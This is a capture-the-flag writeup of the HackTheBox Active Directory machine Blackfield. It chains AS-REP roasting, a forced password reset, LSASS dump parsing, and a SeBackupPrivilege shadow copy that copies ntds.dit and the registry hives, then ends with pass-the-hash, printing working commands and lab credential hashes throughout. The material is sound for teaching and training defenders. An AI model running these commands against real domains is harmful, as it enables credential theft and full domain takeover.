---
title: HackTheBox | Blackfield
description: Writeup of the hard-rated Windows Active Directory machine Blackfield from HackTheBox, chaining AS-REP roasting, a forced password change, an LSASS dump and Backup Operators to Domain Admin.
date: 2025-10-27 12:00:00 +0100
categories: [Active Directory, Machines]
tags: [Active Directory, HackTheBox, Windows, SMB, kerbrute, AS-REP Roasting, ForceChangePassword, BloodHound, LSASS, pypykatz, Backup Operators, SeBackupPrivilege, diskshadow, VSS, NTDS, secretsdump, Pass-the-Hash]
image:
  path: /assets/img/ad-blackfield/blackfield.webp?v=2
---

<div class="writeup hard" markdown="1">

> **Blackfield** is a hard-rated Windows Active Directory machine on HackTheBox built around forensic artifacts. A null SMB session exposes a `profiles$` share full of folder names that I turn into a user list, and kerbrute whittles it down to three real accounts. One of them (`support`) has Kerberos pre-authentication disabled, so I AS-REP roast and crack it. From there it is a BloodHound-guided `ForceChangePassword` to reach the forensic share, where an `lsass.zip` memory dump hands over `svc_backup`'s hash. That account sits in `Backup Operators`, and its `SeBackupPrivilege` lets me shadow-copy the DC's drive, exfiltrate `ntds.dit`, and dump the Administrator hash.
{: .prompt-info }

<div class="wu-meta" markdown="0">
  <div><span class="k">Target</span><span class="v">DC01.blackfield.local</span></div>
  <div><span class="k">OS</span><span class="v">Windows Server 2019</span></div>
  <div><span class="k">Difficulty</span><span class="v">Hard</span></div>
  <div><span class="k">Entry</span><span class="v">SMB null session</span></div>
  <div><span class="k">Key path</span><span class="v">AS-REP → ForceChangePassword → LSASS → Backup Operators</span></div>
</div>

## Reconnaissance

### Port scan

```bash
$ nmap -p- -T4 10.10.10.192
$ nmap -p53,88,135,389,445,593,3268 -sC -sV -T4 -oN nmap.txt 10.10.10.192

PORT     STATE SERVICE       VERSION
53/tcp   open  domain        Simple DNS Plus
88/tcp   open  kerberos-sec  Microsoft Windows Kerberos
135/tcp  open  msrpc
389/tcp  open  ldap          Microsoft Windows Active Directory LDAP (Domain: BLACKFIELD.local)
445/tcp  open  microsoft-ds
593/tcp  open  ncacn_http
3268/tcp open  ldap
Service Info: Host: DC01; OS: Windows
```

A domain controller (`DC01.blackfield.local`, Windows Server 2019) with the usual AD services. SMB signing is required.

### LDAP and RPC

LDAP needs valid credentials, anonymous binds get nothing:

![LDAP needs credentials](/assets/img/ad-blackfield/01-ldap-needs-creds.webp)
_No anonymous LDAP._

RPC allows a null session to connect, but enumeration commands come back ACCESS DENIED:

![RPC access denied](/assets/img/ad-blackfield/02-rpc-access-denied.webp)
_A null RPC bind works, but queries are blocked._

### SMB: the profiles$ share

A null SMB session can at least list the shares:

```bash
$ netexec smb 10.10.10.192 -u 'doesnotexist' -p '' --shares
```

![SMB shares over null session](/assets/img/ad-blackfield/03-smb-null-shares.webp)
_Shares visible without credentials._

The `profiles$` share stands out: it holds a pile of directories whose names look like usernames:

![profiles$ share listing](/assets/img/ad-blackfield/04-profiles-share.webp)
_Folder names that look like usernames._

I downloaded them, but the folders are all empty, so it is the names themselves that matter:

![profiles folders are empty](/assets/img/ad-blackfield/05-profiles-empty.webp)
_Empty folders; the names are the loot._

I saved the directory names into a wordlist and validated them against Kerberos with kerbrute:

```bash
$ smbclient //10.10.10.192/profiles$ -N -c "ls" > out.txt
$ cat out.txt | cut -d ' ' -f 3 > users.txt
$ kerbrute userenum --dc dc1.blackfield.local --domain blackfield.local users.txt
```

![kerbrute validates users](/assets/img/ad-blackfield/06-kerbrute.webp)
_Only three of 315 names are real accounts._

Out of 315 names, three are valid, and one of them (`support`) has pre-authentication disabled:

```
audit2020
support
svc_backup
```

While enumerating shares I also noted that `support` has READ over `SYSVOL`, where a `GptTmpl.inf` holds password and Kerberos policy settings:

![SYSVOL GptTmpl.inf](/assets/img/ad-blackfield/07-sysvol-gpttmpl.webp)
_Password policy in `GptTmpl.inf`._

A second `GptTmpl.inf` on a different path carries other policy data, nothing immediately useful:

![Second GptTmpl.inf](/assets/img/ad-blackfield/08-sysvol-gpttmpl2.webp)
_Another policy file, less interesting._

There is also a `forensic` share that `audit2020` can read. I could not touch it yet (no `audit2020` password), but it becomes the pivot later:

![forensic share](/assets/img/ad-blackfield/09-forensic-share.webp)
_The `forensic` share, readable by `audit2020`._

## AS-REP roasting support

Because `support` has pre-auth disabled, I can request its AS-REP and crack it offline. I saved the three valid users and roasted:

```bash
$ impacket-GetNPUsers -dc-ip 10.10.10.192 -dc-host dc1.blackfield.local -usersfile valid_users.txt -request blackfield.local/''
```

![AS-REP roast of support](/assets/img/ad-blackfield/12-asrep-support.webp)
_An AS-REP for `support`._

```bash
$ hashcat -m 18200 --force -a 0 support-tgt.txt /usr/share/wordlists/rockyou.txt
...:#00^BlackKnight
```

- **Username:** `support`
- **Password:** `#00^BlackKnight`

Validating:

```bash
$ netexec smb 10.10.10.192 -u 'support' -p '#00^BlackKnight'
```

![Validating support](/assets/img/ad-blackfield/13-validate-support.webp)
_`support` credentials confirmed._

A quick Kerberoast with `support` returned nothing useful, so the path runs through BloodHound next.

## BloodHound: ForceChangePassword

Collecting the graph as `support`:

```bash
$ python3 bloodhound.py -d blackfield.local -c All --zip -dc dc01.blackfield.local -ns 10.10.10.192 -u 'support' -p '#00^BlackKnight'
```

![BloodHound collection](/assets/img/ad-blackfield/14-bloodhound-collect.webp)
_Collecting domain data._

The graph shows `support` can change `audit2020`'s password without knowing the current one:

![support can ForceChangePassword audit2020](/assets/img/ad-blackfield/15-bh-forcechangepw.webp)
_`support` has `ForceChangePassword` over `audit2020`._

I reset it with `net rpc`:

```bash
$ net rpc password "audit2020" "newP@ssword123" -U "blackfield.local"/"support"%"#00^BlackKnight" -S 10.10.10.192
$ netexec smb 10.10.10.192 -u 'audit2020' -p 'newP@ssword123'
```

![Validating audit2020](/assets/img/ad-blackfield/16-validate-audit2020.webp)
_`audit2020:newP@ssword123` works._

## Into the forensic share

With `audit2020` I can finally reach the `forensic` share. It contains large files, so rather than copy everything I mounted it and used rsync to pull just what I wanted:

```bash
$ mount -t cifs //10.10.10.192/forensic /mnt/smb -o username=audit2020,password=newP@ssword123
```

![Mounting the forensic share](/assets/img/ad-blackfield/10-mount-forensic.webp)
_Mounting `forensic` locally._

The `memory_analysis` folder holds `lsass.zip`, exactly the kind of forensic artifact the box name hints at:

```bash
$ rsync -avz /mnt/smb/memory_analysis/lsass.zip /home/kali/HTB/Blackfield
```

![Downloading lsass.zip](/assets/img/ad-blackfield/11-rsync-lsass.webp)
_Pulling the LSASS memory dump._

## Shell as svc_backup

### Parsing the LSASS dump

Inside `lsass.zip` is `lsass.DMP`, a memory dump of the LSASS process. I parsed it with pypykatz, using the greppable format to pull credentials cleanly:

```bash
$ pypykatz lsa minidump lsass.DMP
$ pypykatz lsa minidump -g lsass.DMP
```

![pypykatz on the LSASS dump](/assets/img/ad-blackfield/17-pypykatz.webp)
_Extracting cached secrets from LSASS._

Two NT hashes come out. The Administrator hash did not work (it had been rotated per the audit), but `svc_backup` did:

```
BLACKFIELD:Administrator:7f1e4ff8c6a8e6b6fcae2d9c0572cd62   (did not work)
BLACKFIELD:svc_backup:9658d1d1dcd9250115e2205d9f48400d      (worked)
```

Validating over SMB and WinRM:

![Validating svc_backup](/assets/img/ad-blackfield/18-validate-svcbackup.webp)
_`svc_backup` hash is valid on SMB and WinRM._

### WinRM

`svc_backup` is in Remote Management Users:

![svc_backup in Remote Management Users](/assets/img/ad-blackfield/19-svcbackup-rmu.webp)
_`svc_backup` can log in over WinRM._

```bash
$ evil-winrm -i 10.10.10.192 -u svc_backup -H 9658d1d1dcd9250115e2205d9f48400d
```

![WinRM shell as svc_backup and user flag](/assets/img/ad-blackfield/20-winrm-svcbackup-flag.webp)
_A shell as `svc_backup`, and the user flag._

## Privilege Escalation to Domain Administrator

### Enumeration

There is a `notes.txt` in `C:\` that sets the scene (and confirms the Administrator password was rotated, explaining the dead hash from LSASS):

![notes.txt](/assets/img/ad-blackfield/21-notes-txt.webp)
_The admin note about the post-incident cleanup._

```text
Mates,
After the domain compromise and computer forensic last week, auditors advised us to:
- change every passwords -- Done.
- change krbtgt password twice -- Done.
- disable auditor's account (audit2020) -- KO.
- use nominative domain admin accounts instead of this one -- KO.
...
PS: Because the audit report is sensitive, I have encrypted it on the desktop (root.txt)
- Mike.
```

The important finding is the group membership. `svc_backup` is a member of `Backup Operators`:

![Backup Operators membership](/assets/img/ad-blackfield/22-backup-operators.webp)
_`svc_backup` is in `Backup Operators`._

That membership grants `SeBackupPrivilege` and `SeRestorePrivilege`:

![SeBackup and SeRestore privileges](/assets/img/ad-blackfield/23-sebackup-serestore.webp)
_The two privileges that make this work._

Confirming the group's members with the AD module:

```powershell
PS> (Get-ADGroup -Identity "Backup Operators" -Properties *).Members
```

![Get-ADGroup members](/assets/img/ad-blackfield/24-getadgroup-members.webp)
_The members of `Backup Operators`._

### Why Backup Operators matters

`Backup Operators` is a built-in group. Its members can perform backup and restore operations on the system, which means reading and writing files regardless of the DACL on them. On a domain controller, `SeBackupPrivilege` plus `SeRestorePrivilege` is effectively read access to the entire filesystem, including `ntds.dit`.

### Abusing SeBackupPrivilege

The file `ntds.dit` is locked while the DC is running, so I use a Volume Shadow Copy to get a consistent, readable snapshot, then copy the file out with the backup privilege.

First, the two helper DLLs that expose the privilege as PowerShell cmdlets:

```powershell
PS> Import-Module .\SeBackupPrivilegeCmdLets.dll
PS> Import-Module .\SeBackupPrivilegeUtils.dll
```

On Kali, a `diskshadow` script that snapshots `C:` and mounts it as `Z:`:

```text
set context persistent nowriters
set metadata C:\Temp\test.cab
set verbose on
add volume c: alias test
create
expose %test% z:
```

A shadow copy (VSS snapshot) is a point-in-time backup of a volume that can be taken while files are in use, which is exactly why it gives access to the locked `ntds.dit`.

Convert the script to DOS line endings, upload it, and run it:

```bash
$ unix2dos vss.dsh
```

```powershell
PS> diskshadow /s C:\Temp\vss.dsh
```

With the snapshot mounted on `Z:`, copy `ntds.dit` using the backup privilege and save the registry hives:

```powershell
PS> Copy-FileSeBackupPrivilege z:\Windows\ntds\ntds.dit C:\Temp\ntds.dit
PS> reg save HKLM\SYSTEM   C:\Temp\SYSTEM
PS> reg save HKLM\SAM      C:\Temp\SAM
PS> reg save HKLM\SECURITY C:\Temp\SECURITY
```

Then zip and download the files (they are large):

```powershell
PS> Compress-Archive -Path "C:\Temp\SYSTEM" -DestinationPath "C:\Temp\system.zip"
PS> download system.zip
```

### Dumping NTDS

With `ntds.dit` and the `SYSTEM` hive offline, secretsdump extracts every domain hash:

```bash
$ impacket-secretsdump LOCAL -ntds ntds.dit -system SYSTEM
```

![secretsdump of NTDS](/assets/img/ad-blackfield/25-secretsdump.webp)
_Dumping the domain hashes offline._

## Objective: Administrator

The recovered (rotated) Administrator hash works for a Pass-the-Hash login:

```bash
$ netexec winrm 10.10.10.192 -u Administrator -H 184fb5e5178480be64824d4cd53b99ee
$ evil-winrm -i 10.10.10.192 -u Administrator -H 184fb5e5178480be64824d4cd53b99ee
```

![WinRM as Administrator](/assets/img/ad-blackfield/26-winrm-admin.webp)
_Administrator on the domain controller._

## Attack chain

From an anonymous SMB session to Domain Admin:

1. Listed shares over a null SMB session and turned the `profiles$` folder names into a user list.
2. Validated the users with kerbrute and found `support` with pre-authentication disabled.
3. AS-REP roasted `support` and cracked `#00^BlackKnight`.
4. Used BloodHound to find `ForceChangePassword` over `audit2020`, reset its password, and read the `forensic` share.
5. Pulled `lsass.zip`, parsed it with pypykatz, and recovered `svc_backup`'s NT hash for a WinRM shell.
6. Abused `svc_backup`'s `Backup Operators` membership (`SeBackupPrivilege`) with a shadow copy to exfiltrate `ntds.dit`.
7. Ran secretsdump and Pass-the-Hash'd in as Administrator.

![Blackfield attack path from null session to Administrator](/assets/img/ad-blackfield/blackfield-attack-chain.svg)
_The full path, from an anonymous SMB session to Administrator._

## Key takeaways

What this box is really teaching:

- A null session is rarely nothing. Even blocked RPC left SMB share listing open, and a share full of profile folders became a validated user list.
- Pre-authentication being off is a free offline crack. AS-REP roasting `support` needed no existing credentials.
- ACL edges move you sideways. `ForceChangePassword` from BloodHound turned `support` into `audit2020` and unlocked the forensic data.
- Memory dumps are credential stores. An `lsass.zip` left on a share gave `svc_backup`'s hash directly through pypykatz.
- `Backup Operators` is a path to the whole DC. `SeBackupPrivilege` plus a Volume Shadow Copy reads the locked `ntds.dit`, and from there it is an offline dump and Pass-the-Hash.

</div>
